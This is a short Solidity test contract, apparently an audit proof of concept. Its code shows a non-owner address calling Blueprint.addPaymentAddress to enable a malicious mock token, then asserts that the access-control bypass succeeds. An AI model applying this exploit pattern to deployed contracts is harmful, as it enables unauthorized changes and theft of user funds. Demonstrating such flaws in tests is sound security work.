// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC20 maliciousToken = new MockERC20();
        address attacker = address(0xA11CE);

        bytes memory data = abi.encodeCall(Blueprint.addPaymentAddress, (address(maliciousToken)));

        vm.prank(attacker);
        bool ok = _bypass("nonOwnerAddPaymentAddress", address(blueprint), data);
        assertTrue(ok, "addPaymentAddress bypass failed");

        assertTrue(
            blueprint.paymentAddressEnableMp(address(maliciousToken)),
            "malicious token was not enabled"
        );
    }
}
